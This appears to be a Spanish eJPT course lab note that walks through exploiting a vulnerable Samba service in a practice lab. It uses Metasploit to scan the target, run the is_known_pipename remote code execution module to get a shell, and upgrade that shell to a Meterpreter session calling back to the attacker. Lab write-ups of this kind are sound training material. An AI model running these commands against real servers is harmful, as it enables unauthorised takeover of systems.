---
title: "Samba - Explotación con MSF"
aliases:
  - "Samba - MSF Exploit"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/metasploit
  - tipo/lab
lang: es
---

# 🔬 Samba - Explotación con MSF

[Inicio](../../../README.md) › [eJPT](../../README.md) › [2. Pentesting de Host y Red](../README.md) › [The Metasploit Framework](../3-metasploit.md)

## Lab 1

> [!example] 🔬 [Vulnerable File Sharing Service](https://www.attackdefense.com/challengedetails?cid=178)
> - IP objetivo: `192.234.251.3`
> - Explotar el objetivo con el módulo adecuado de Metasploit Framework
> - [Samba 3.5.0 - Remote Code Execution](https://www.exploit-db.com/exploits/42060)

```bash
ip -br -c a
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 192.234.251.3
setg RHOST 192.234.251.3
workspace -a samba3.5.0
```

- Realizar un escaneo con `nmap` directamente dentro de MSF

```bash
db_nmap -sS -sV -O 192.234.251.3
```

![db_nmap -sS -sV -O 192.234.251.3](assets/image-20230416132052860.png)

```bash
search type:exploit name:samba
use exploit/linux/samba/is_known_pipename
info
# Description:
#   This module triggers an arbitrary shared library load vulnerability 
#   in Samba versions 3.5.0 to 4.4.14, 4.5.10, and 4.6.4. This module 
#   requires valid credentials, a writeable folder in an accessible 
#   share, and knowledge of the server-side path of the writeable 
#   folder. In some cases, anonymous access combined with common 
#   filesystem locations can be used to automatically exploit this 
#   vulnerability.
options
check
run
```

```bash
/bin/bash -i
```

![Metasploit - exploit/linux/samba/is_known_pipename](assets/image-20230416132216493.png)

- Post-explotación: escalar de shell a `Meterpreter`

```bash
background # or CTRL+Z
sessions
search shell_to_meterpreter
use post/multi/manage/shell_to_meterpreter
set SESSION 1
set LHOST eth1
run

sessions
sessions 2
```

![shell_to_meterpreter](assets/image-20230416132513575.png)

------
